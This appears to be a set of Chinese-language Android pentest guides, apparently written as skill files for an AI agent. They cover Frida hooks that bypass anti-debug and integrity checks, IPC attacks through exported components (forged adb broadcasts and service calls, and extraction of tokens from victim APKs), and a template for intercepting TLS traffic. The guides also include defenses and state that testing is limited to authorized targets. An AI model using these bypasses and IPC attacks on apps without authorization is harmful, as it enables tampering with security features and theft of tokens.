            console.log("[*] Anti-debug: ptrace(TRACEME) bypassed");
            args[0] = ptr(-1);  // 改为无效请求
        }
    }
});

// Android: Hook Debug.isDebuggerConnected
Java.perform(function() {
    var Debug = Java.use("android.os.Debug");
    Debug.isDebuggerConnected.implementation = function() {
        console.log("[*] Anti-debug: isDebuggerConnected bypassed");
        return false;
    };
});
```

---

## 完整性校验

### 常见校验方式

| 方式 | 分析方法 |
|------|---------|
| APK 签名校验 | 提取签名证书对比 → 搜索 `PackageManager.GET_SIGNATURES` |
| .so 文件哈希校验 | 定位校验代码 → Patch 跳过 |
| dex CRC 校验 | 搜索 `CRC32`/`Adler32` 调用 |
| assets 文件校验 | 搜索 `MessageDigest`/`DigestUtils` |

### 绕过方法

```
1. 定位校验函数（搜索相关 API 调用）
2. Frida Hook 使校验函数始终返回成功
3. 或直接 Patch 二进制（条件跳转 → 无条件跳转）
```

---

## IPC 安全漏洞

### 概述

Android 应用的四大组件（Activity/Service/Receiver/Provider）可以通过 `android:exported` 属性暴露给其他应用。如果 exported 组件没有配合 permission 保护，任何第三方应用都可以触发它，导致未授权操作。

这是移动端最常见的架构级漏洞之一，不需要 Frida、不需要 root，只需要标准 Android API。

### Exported Component 审计清单

在 `AndroidManifest.xml` 中逐个检查以下危险信号：

| 组件类型 | 危险信号 | 检查方法 |
|---------|---------|---------|
| `<service>` | `exported="true"` 且无 `android:permission` | grep `exported.*true` 后检查同标签是否有 `permission` 属性 |
| `<receiver>` | `exported="true"` 且无 `android:permission` | 同上 |
| `<provider>` | `exported="true"` 且无 `android:permission` | 同上，额外检查 `grantUriPermissions` |
| `<activity>` | `exported="true"` 且无 intent-filter（不应导出） | 非入口 Activity 不应 exported |

**快速审计命令**：

```bash
# 列出所有 exported 组件及其 permission 状态
apktool d app.apk -o unpacked
grep -n 'exported="true"' unpacked/AndroidManifest.xml
# 对每个匹配行，检查同一标签是否有 android:permission 属性
```

**关键判断**：

- `exported="true"` + 有 `android:permission` → ✅ 有保护（需检查 permission 级别）
- `exported="true"` + 无 `android:permission` → 🚨 无保护，任何应用可调用
- `exported="true"` + `<intent-filter>` → 在 Android 12+ 必须显式设 `exported="true"`，旧版本默认 exported

### Permission 配置审计

**正确 vs 错误对比**：

```xml
<!-- ❌ 错误：exported 但无 permission -->
<service android:exported="true" android:name=".SecurityService"/>

<!-- ❌ 错误：用了 normal/dangerous 级别 permission（第三方可申请） -->
<permission android:name="com.example.MY_PERM" android:protectionLevel="normal"/>
<service android:exported="true" android:permission="com.example.MY_PERM" .../>

<!-- ✅ 正确：signature 级别 permission（只有同签名应用可获取） -->
<permission android:name="com.example.MY_PERM" android:protectionLevel="signature"/>
<uses-permission android:name="com.example.MY_PERM"/>
<service android:exported="true" android:permission="com.example.MY_PERM" .../>
```

**protectionLevel 含义**：

| 级别 | 谁能获取 | 安全性 |
|------|---------|--------|
| `normal` | 所有应用 | ❌ 无保护 |
| `dangerous` | 用户授权 | ❌ 用户可能被诱导授权 |
| `signature` | 同签名应用 | ✅ 安全 |
| `signatureOrSystem` | 同签名或系统应用 | ✅ 安全 |

### Broadcast 劫持

**场景**：`BroadcastReceiver` 是 `exported=true` 且无 permission 保护，任何应用可以向它发送恶意广播。

**攻击步骤**：

```bash
# 1. 从 Manifest 中找到 Receiver 的 action 名称
#    <action android:name="com.example.SOME_ACTION"/>

# 2. 发送广播（携带 extras 伪造参数）
adb shell am broadcast \
    -n com.example/.TargetReceiver \
    -a com.example.SOME_ACTION \
    --es key 'value'

# 3. 如果 Receiver 转发给 Service，直接攻击 Receiver 通常更隐蔽
#    因为 Receiver 不验证发送者身份
```

**常见利用场景**：

| 场景 | action | 影响 |
|------|--------|------|
| 禁用安全功能 | `STOP_SECURITY` / `STOP_PROTECTION` | 安全服务停止 |
| 启动未授权操作 | `START_*` 类 action | 触发付费/危险操作 |
| 修改配置 | `UPDATE_CONFIG` / `SET_*` | 篡改应用状态 |
| 绕过认证 | 携带伪造 token 的 extras | 伪造合法调用 |

### Service 伪造

**场景**：`Service` 是 `exported=true` 且无 permission 保护，任何应用可以 `startService` 或 `bindService`。

**攻击步骤**：

```bash
# 1. 从 Manifest 找到 Service 类名
#    <service android:exported="true" android:name=".SecurityService"/>

# 2. 通过 am startservice 发送指令
adb shell am startservice \
    -n com.example/.SecurityService \
    -a com.example.START_SECURITY \
    --es security_token 'extracted_token'

# 3. 验证 Service 状态变化
adb shell dumpsys activity services com.example
```

### Token 提取配合 IPC 攻击

当 IPC 组件需要 token 认证时，token 通常可以从以下位置提取：

| Token 位置 | 提取方法 | 难度 |
|-----------|---------|------|
| Java 代码硬编码 | jadx 反编译 → 搜索字符串常量 | 低 |
| Native library（.so） | `strings lib/*.so` → 搜索特征前缀 | 低 |
| SharedPreferences | adb shell `cat /data/data/pkg/shared_prefs/*.xml`（需 root） | 中 |
| APK 资源文件 | apktool 解包 → 搜索 res/assets | 低 |
| 运行时从 APK 提取 | PackageManager.getSourceDir() → ZipInputStream → strings | 低 |

**运行时提取示例（PoC 代码片段）**：

```java
// 从 victim APK 中提取 .so 文件并搜索 token
ApplicationInfo info = pm.getApplicationInfo(victimPackage, 0);
ZipInputStream zis = new ZipInputStream(new FileInputStream(info.sourceDir));
// 遍历 ZIP 条目，找到 lib/*/libxxx.so
// 在二进制数据中搜索已知前缀的可打印字符串
```

### 快速验证流程

不需要写 PoC 就能快速验证 IPC 漏洞：

```bash
# Step 1: 确认 victim 应用已安装
adb shell pm list packages | grep <victim>

# Step 2: 启动 victim 的目标组件（通过 exported Service）
adb shell am startservice -n <pkg>/.<Service> -a <ACTION> --es <key> '<value>'

# Step 3: 检查组件状态变化
adb shell dumpsys activity services <pkg>
adb shell dumpsys activity broadcasts <pkg>

# Step 4: 如果验证成功，再开发正式 PoC APK
```

### 防御建议

| 防御点 | 具体措施 | 阻断的攻击 |
|--------|---------|-----------|
| Component exported | 不需要外部访问的组件设 `exported="false"` | 所有 IPC 攻击 |
| Permission 保护 | exported 组件加 `android:permission` + `protectionLevel="signature"` | 第三方应用调用 |
| Sender 验证 | 代码中检查 `Binder.getCallingUid()` 和包名 | 即使 token 泄露 |
| Token 动态化 | 运行时生成 token，存储在 Android Keystore 中 | 静态提取攻击 |
| Intent 验证 | 验证 intent 的 action、extras 类型和值范围 | 参数注入 |

<!-- from mobile-principles.md -->
# 移动端逆向核心原则

> 从 secplan 领域编排器提取的通用方法论，去掉了任务编排与框架运行时引用。读完自行判断，非硬性规则。

## 逆向分析核心原则

1. **找关键点，不逆向机制** — 目标是找到关键调用、关键值、关键跳转
2. **绕过优先于逆向** — 除非用户明确要求分析保护机制本身，否则寻找最短绕过路径
3. **模式识别优于从零分析** — 已知模式直接利用
4. **静态+动态结合** — 静态分析卡住时切换动态（Frida Hook）
5. **跨层追踪** — Java↔Native 调用是移动端特有场景，必须关注 JNI 边界
6. **假设必须验证** — 假设使用标准算法时，先验证再深入

## 移动端特有约束

- **设备安全**：不执行可能损坏用户设备的操作；设备操作前校验在线状态
- **Frida 反检测**：frida-server 使用非默认端口和随机文件名；首次操作前先读 `mobile-frida.md`
- **架构确认优先**：分析 .so 前必须用 `adb shell uname -m` 确认实际架构
- **禁止编造结论**：分析结果必须区分「事实」和「推测」（标注置信度）
- **安全红线**：不向生产环境发送破坏性请求，CTF 靶机和授权测试环境除外

## frida 17.x Bridge 规则

> Python SDK 中 Java/ObjC Hook 必须走 `frida.Compiler` 编译 TypeScript，禁止直接 `session.create_script("Java.perform(...)")`。
> frida CLI 和纯 Native Hook（Interceptor）不受影响。详见 `frida-17x-bridge.md`。

<!-- from tls-traffic-interception.md -->
# TLS 流量拦截模式

> 通过 Frida Hook connect/read 系统调用，追踪 SSL 连接并识别 TLS 记录类型。适用于：需要拦截移动应用的 HTTPS 流量（通常与 SSL bypass 配合使用）。
> 触发条件：需要监控或拦截 TLS 加密流量（检测 HTTP 响应到达、统计流量、MITM 响应篡改）。

---

## 1. TLS 记录格式速查

TLS 协议在 TCP 之上封装了"记录"结构。每条 TLS 记录的第一个字节表示类型：

```
TLS 记录格式：
┌──────┬──────┬──────────────┐
│ 类型 │ 版本 │ 长度 | 数据  │
│ 1字节│2字节 │ 2字节 | ...   │
└──────┴──────┴──────────────┘

类型值：
0x16 = Handshake（握手：ClientHello、ServerHello 等）
0x17 = Application Data（应用数据：加密的 HTTP 请求/响应）
0x15 = Alert（警告/错误，如证书验证失败）
0x14 = ChangeCipherSpec（加密规格变更）
```

**拦截 HTTP 响应的关键**：当 `read()` 返回的数据第一个字节为 `0x17` 时，表示收到了加密的 HTTP 响应。

---

## 2. 完整拦截代码模板

```javascript
// tls_intercept.js — TLS 流量拦截模板
// 用途: 追踪 SSL 连接，识别 TLS Application Data（加密的 HTTP 响应）
// 使用方式: 与 SSL bypass 脚本合并使用

var libc = Process.getModuleByName("libc.so");

// === 步骤 1: 通过 connect() Hook 追踪 SSL 连接的 fd ===
// connect() 的 sockaddr 结构中包含目标端口，端口 443 = SSL 连接

var sslFd = -1;  // 记录 SSL 连接的文件描述符

Interceptor.attach(libc.getExportByName("connect"), {
    onEnter: function(args) {
        try {
            var sockaddr = args[1];
            var family = sockaddr.readU16();  // sockaddr.sa_family
            if (family === 2) {  // AF_INET (IPv4)
                // 端口在 sockaddr_in.sin_port，网络字节序（大端）
                var port = (sockaddr.add(2).readU8() << 8) | sockaddr.add(3).readU8();
                if (port === 443) {
                    sslFd = args[0].toInt32();
                    console.log("[NET] SSL connection on fd=" + sslFd);
                }
            }
        } catch(e) {}
    }
});

// === 步骤 2: 通过 read() Hook 检测 TLS AppData ===
// 当 read() 从 SSL fd 读取数据且首字节为 0x17 时，表示收到 HTTP 响应

var tlsReads = 0;

Interceptor.attach(libc.getExportByName("read"), {
    onEnter: function(args) {
        this._fd = args[0].toInt32();
        this._buf = args[1];  // 保存缓冲区指针
    },
    onLeave: function(retval) {
        var len = retval.toInt32();
        if (len <= 0 || this._fd !== sslFd) return;

        try {
            var type = this._buf.readU8();  // 读取 TLS 记录类型
            if (type === 0x16) {
                console.log("[TLS] Handshake data on fd=" + this._fd + " len=" + len);
            } else if (type === 0x17) {
                tlsReads++;
                console.log("[TLS] AppData #" + tlsReads + " on fd=" + this._fd + " len=" + len);
                // 这里是拦截点：TLS 解密后的 HTTP 响应
                // 对于响应篡改，用 popen("curl ...") 获取原始响应
                // 详见 frida-native-shell-tricks.md
            } else if (type === 0x15) {
                console.log("[TLS] Alert on fd=" + this._fd + " len=" + len);
            }
        } catch(e) {}
    }
});

console.log("[*] TLS traffic interception loaded");
```

---

## 3. 与 MITM 方案的关系

本模板是 MITM 方案 B（SSL bypass + 流量拦截，仅日志）的流量拦截组件。完整 MITM 方案选型（含可注入到 APP 的方案 D）见 `mitm-methodology.md`。

典型组合：
1. SSL bypass（让应用信任系统 CA）→ 详见 `flutter-ssl-bypass.md`
2. TLS 流量拦截（本文件）→ 检测 HTTP 响应到达
3. 响应篡改（popen + curl，仅日志）→ 详见 `frida-native-shell-tricks.md` §2.2

> ⚠ 本文件描述的方案 B 只能日志/证明拦截，不能让 APP 显示篡改内容。如需真实 MITM 注入，使用方案 D（系统 CA + SSL Bypass + HTTPS 代理），详见 `mitm-methodology.md` §2.5。

---

## 4. 注意事项

| 注意项 | 说明 |
|--------|------|
| fd 追踪局限 | 只追踪最近一个连接到 443 端口的 fd。如果应用同时有多个 SSL 连接，需改为数组存储 |
| 数据仍加密 | read() 看到的是 TLS 加密后的数据（0x17 开头），不能直接读取 HTTP 内容 |
| 延迟处理 | TLS AppData 到达后需要等待 BoringSSL 解密，篡改响应建议用 setTimeout 延迟 1-2 秒 |
| 与 DNS 重定向冲突 | 不要同时使用 DNS 重定向和此拦截模式，详见 `mitm-methodology.md` §3 |

